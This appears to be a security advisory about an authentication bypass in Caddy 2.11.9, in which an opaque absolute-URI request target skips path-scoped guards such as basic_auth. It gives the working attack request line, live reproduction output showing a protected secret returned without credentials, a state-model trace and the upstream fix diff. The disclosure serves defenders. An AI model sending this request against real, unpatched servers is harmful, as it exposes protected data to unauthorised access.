# Caddy 2.11.9 path guards can be bypassed with an opaque HTTP request target

`caddy:2.11.9`, the latest official release and Docker image (GitHub release published 2026-11-05, image built 2026-11-05), routes requests by `r.URL.Path` but does not reject requests whose URL has an opaque target (`r.URL.Opaque != ""`) and an empty path. An HTTP/1.1 client can send `GET http:http://opaque.example/admin/secret HTTP/1.1`; Go parses that as `URL.Opaque = "http://opaque.example/admin/secret"` with `URL.Path = ""`. A Caddy `path /admin/*` matcher therefore receives the empty path, not `/admin/secret`, so path-scoped middleware such as `basic_auth`, `forward_auth` or header rules attached to that matcher never runs. The reverse proxy clears `URL.Scheme` and `URL.Host` but leaves `URL.Opaque` intact, and Go serializes the opaque value as the outgoing request target. A backend such as nginx parses the forwarded absolute URI and serves `/admin/secret` without credentials. Upstream fixed the bug on `master` in commit `13ae3457cfe6f88be48555e071b4f0a9553990f6` on 2026-11-11, but no release or tag after `v2.11.9` contains the fix as of 2026-12-19.

## The bug

In Caddy `v2.11.9`, the `path` matcher (`modules/caddyhttp/matchers.go:435-442`) matches only `r.URL.Path`:

```go
func (m MatchPath) MatchWithError(r *http.Request) (bool, error) {
    // ...
    reqPath := normalizeWindowsPath(strings.ToLower(r.URL.Path))
```

`Server.ServeHTTP` (`modules/caddyhttp/server.go:554`) begins routing without checking `r.URL.Opaque`. In the reverse proxy, `cloneRequest` (`modules/caddyhttp/reverseproxy/reverseproxy.go:1642-1660`) sanitizes `Scheme` and `Host` in the request-line URL but not `Opaque`:

```go
newURL.Scheme = ""
newURL.Host = ""
req.URL = newURL
```

An HTTP/1.1 request target `http:http://opaque.example/admin/secret` has scheme `http` followed by an opaque component, so `net/http` sets `URL.Scheme = "http"`, `URL.Opaque = "http://opaque.example/admin/secret"` and leaves `URL.Path = ""`. Caddy's path matcher compares the empty path against `/admin/*` and does not match; the request bypasses the `basic_auth` handler attached to `@admin` and reaches `reverse_proxy`. When the proxy writes the request, the preserved `Opaque` value becomes the outbound request target `http://opaque.example/admin/secret`. The backend nginx treats that absolute-form URI as path `/admin/secret` and returns the protected content with no `Authorization` header.

A live stack on non-loopback `172.31.2.11:39639` used the official `caddy:2.11.9` Docker image in front of `nginx:alpine`, with `basic_auth @admin` around `path /admin/*` and `reverse_proxy` to the backend. Without credentials, plain `GET /admin/secret` returned `401`; with credentials it returned `200` and `ADMIN_SECRET_FROM_BACKEND`. The opaque-target request with no credentials returned the same `200` body, and the backend log shows the absolute-URI request line and a missing authenticated user:

```console
$ PORT=39639 IP=172.31.2.11 bash audit/repro/caddy-opaque-target-path-guard-bypass.sh
=== target image ===
tag=[caddy:2.11.9] digest=caddy@sha256:ba5419d52b77fc3e52d78418342ed27f009d9d36dbae790d12a5dfbbde1b4ab7 created=2026-11-05T19:37:08.620385055Z
v2.11.9 h1:bhZtcRKQOq0fuLvEgCdPYvUxXyGn9kzjG4lh2332DTE=
=== starting isolated stack on 172.31.2.11:39639 ===
=== baseline: public path ===
HTTP/1.1 200 OK
Content-Length: 10
Content-Type: text/plain
Date: Sat, 19 Dec 2026 01:48:12 GMT
Server: nginx/1.31.11
Via: 1.1 Caddy

PUBLIC_OK
=== baseline: protected /admin/secret without credentials ===
HTTP status: 401
=== baseline: protected /admin/secret with credentials ===
HTTP/1.1 200 OK
Content-Length: 26
Content-Type: text/plain
Date: Sat, 19 Dec 2026 01:48:13 GMT
Server: nginx/1.31.11
Via: 1.1 Caddy

ADMIN_SECRET_FROM_BACKEND
=== attack: opaque absolute-URI request target, no credentials ===
HTTP/1.1 200 OK
Content-Length: 26
Content-Type: text/plain
Date: Sat, 19 Dec 2026 01:48:13 GMT
Server: nginx/1.31.11
Via: 1.1 Caddy
Connection: close

ADMIN_SECRET_FROM_BACKEND
=== backend nginx access log (shows absolute-URI request line) ===
172.26.0.3 - - [19/Dec/2026:01:48:12 +0000] "GET /public HTTP/1.1" 200 10 "-" "curl/8.5.0" "172.31.2.11"
172.26.0.3 - - [19/Dec/2026:01:48:12 +0000] "GET /public HTTP/1.1" 200 10 "-" "curl/8.5.0" "172.31.2.11"
172.26.0.3 - alice [19/Dec/2026:01:48:13 +0000] "GET /admin/secret HTTP/1.1" 200 26 "-" "curl/8.5.0" "172.31.2.11"
172.26.0.3 - - [19/Dec/2026:01:48:13 +0000] "GET http://opaque.example/admin/secret HTTP/1.1" 200 26 "-" "-" "172.31.2.11"
=== PASS: Caddy path guard bypassed by opaque request target ===
```

Exact-version OSV query for `github.com/caddyserver/caddy/v2` at version `2.11.9` returned `{}`. The package-wide OSV list has 35 advisories and the repository has 23 published GitHub security advisories; none mention opaque request targets. Upstream commit `13ae3457cfe6f88be48555e071b4f0a9553990f6` (`caddyhttp: reject opaque targets before routing and proxying`, committed 2026-11-11) says it addresses scan report `e17d2fcd-d50c-4d68-82d1-96519a437a24`, rejects `r.URL.Opaque != ""` with `400 Bad Request` at the start of `Server.ServeHTTP`, and clears `newURL.Opaque` in `cloneRequest`; the GitHub API reports no associated pull request. The latest tag is `v2.11.9` at `0d98caea58`, before the fix, so the fix is unreleased on `master`.

Preconditions: Caddy uses path-based routing to select a security handler (such as `basic_auth`, `forward_auth`, or a path-scoped rewrite/deny rule) before `reverse_proxy`, the backend resolves the forwarded absolute URI to the same protected path, and the attacker can open a raw HTTP/1.1 connection to Caddy. Many HTTP clients will not emit this request target, so the attacker needs control of the request line; ordinary browser requests through the same Caddy route still hit the guard. Caveats: impact depends on what the guard protects; the proof demonstrates a read-only secret endpoint and authentication bypass, not default Caddy exposure, RCE, or a backend vulnerability. The honest CVSS 3.1 baseline is **7.5 High** (`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`); if protected backend routes allow writes or state changes, integrity can also be High (`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`, 9.1). Ports and containers were cleaned up after the run (`39639` closed).

## The model

A path-scoped security guard must make sure every request that reaches a protected backend route has passed the path matcher. The invariant: no unguarded protected response is returned.

```ts
let opaqueTargetSent = false;
let caddyAcceptsOpaqueTarget = false;
let pathGuardSkipped = false;
let proxyForwardsOpaqueTarget = false;
let backendServesProtectedRoute = false;
let unguardedProtectedResponse = false;

export function sendOpaqueRequestTarget(): void {
  if (opaqueTargetSent) return;
  opaqueTargetSent = true;
}

export function acceptOpaqueTarget(): void {
  if (!opaqueTargetSent || caddyAcceptsOpaqueTarget) return;
  caddyAcceptsOpaqueTarget = true;
}

export function skipPathGuardOnEmptyPath(): void {
  if (!caddyAcceptsOpaqueTarget || pathGuardSkipped) return;
  pathGuardSkipped = true;
}

export function forwardOpaqueTarget(): void {
  if (!pathGuardSkipped || proxyForwardsOpaqueTarget) return;
  proxyForwardsOpaqueTarget = true;
}

export function resolveProtectedBackendPath(): void {
  if (!proxyForwardsOpaqueTarget || backendServesProtectedRoute) return;
  backendServesProtectedRoute = true;
}

export function returnUnguardedResponse(): void {
  if (!backendServesProtectedRoute || unguardedProtectedResponse) return;
  unguardedProtectedResponse = true;
}

export function pathGuardBlocksUnguardedAccess(): boolean {
  return !unguardedProtectedResponse;
}
```

## What TLA-ts found

```text
Error: Invariant pathGuardBlocksUnguardedAccess is violated.

State 1: <Initial predicate>
/\ opaqueTargetSent = FALSE
/\ caddyAcceptsOpaqueTarget = FALSE
/\ pathGuardSkipped = FALSE
/\ proxyForwardsOpaqueTarget = FALSE
/\ backendServesProtectedRoute = FALSE
/\ unguardedProtectedResponse = FALSE

State 2: <sendOpaqueRequestTarget>
/\ opaqueTargetSent = TRUE
/\ caddyAcceptsOpaqueTarget = FALSE
/\ pathGuardSkipped = FALSE
/\ proxyForwardsOpaqueTarget = FALSE
/\ backendServesProtectedRoute = FALSE
/\ unguardedProtectedResponse = FALSE

State 3: <acceptOpaqueTarget>
/\ opaqueTargetSent = TRUE
/\ caddyAcceptsOpaqueTarget = TRUE
/\ pathGuardSkipped = FALSE
/\ proxyForwardsOpaqueTarget = FALSE
/\ backendServesProtectedRoute = FALSE
/\ unguardedProtectedResponse = FALSE

State 4: <skipPathGuardOnEmptyPath>
/\ opaqueTargetSent = TRUE
/\ caddyAcceptsOpaqueTarget = TRUE
/\ pathGuardSkipped = TRUE
/\ proxyForwardsOpaqueTarget = FALSE
/\ backendServesProtectedRoute = FALSE
/\ unguardedProtectedResponse = FALSE

State 5: <forwardOpaqueTarget>
/\ opaqueTargetSent = TRUE
/\ caddyAcceptsOpaqueTarget = TRUE
/\ pathGuardSkipped = TRUE
/\ proxyForwardsOpaqueTarget = TRUE
/\ backendServesProtectedRoute = FALSE
/\ unguardedProtectedResponse = FALSE

State 6: <resolveProtectedBackendPath>
/\ opaqueTargetSent = TRUE
/\ caddyAcceptsOpaqueTarget = TRUE
/\ pathGuardSkipped = TRUE
/\ proxyForwardsOpaqueTarget = TRUE
/\ backendServesProtectedRoute = TRUE
/\ unguardedProtectedResponse = FALSE

State 7: <returnUnguardedResponse>
/\ opaqueTargetSent = TRUE
/\ caddyAcceptsOpaqueTarget = TRUE
/\ pathGuardSkipped = TRUE
/\ proxyForwardsOpaqueTarget = TRUE
/\ backendServesProtectedRoute = TRUE
/\ unguardedProtectedResponse = TRUE
```

## The fix

The upstream fix rejects opaque request targets before routing and defensively clears `URL.Opaque` in reverse-proxy clones (production changes from commit `13ae3457`; test files omitted):

```diff
diff --git a/modules/caddyhttp/reverseproxy/reverseproxy.go b/modules/caddyhttp/reverseproxy/reverseproxy.go
index db4e0378..1ca4fc98 100644
--- a/modules/caddyhttp/reverseproxy/reverseproxy.go
+++ b/modules/caddyhttp/reverseproxy/reverseproxy.go
@@ -1827,6 +1827,7 @@ func cloneRequest(origReq *http.Request) *http.Request {
 		// dialer will behave. See #4237 for context.
 		newURL.Scheme = ""
 		newURL.Host = ""
+		newURL.Opaque = ""
 		req.URL = newURL
 	}
 	if origReq.Header != nil {
diff --git a/modules/caddyhttp/server.go b/modules/caddyhttp/server.go
index dd0a33d5..8a743179 100644
--- a/modules/caddyhttp/server.go
+++ b/modules/caddyhttp/server.go
@@ -599,6 +599,14 @@ var (
 func (s *Server) ServeHTTP(w http.ResponseWriter, r *http.Request) {
 	start := time.Now()

+	// Opaque URIs have no routable path but can override the serialized target
+	// when forwarded. Reject them before either normal or error routes run.
+	if r.URL.Opaque != "" {
+		s.logger.Debug("rejecting opaque HTTP request target")
+		http.Error(w, "invalid request target", http.StatusBadRequest)
+		return
+	}
+
 	// Count HTTP/3 requests on connections ServeQUICConn owns. http3.Server
 	// does not track those, so shutdown uses this to tell an idle keepalive
 	// from work that still has to drain.
```
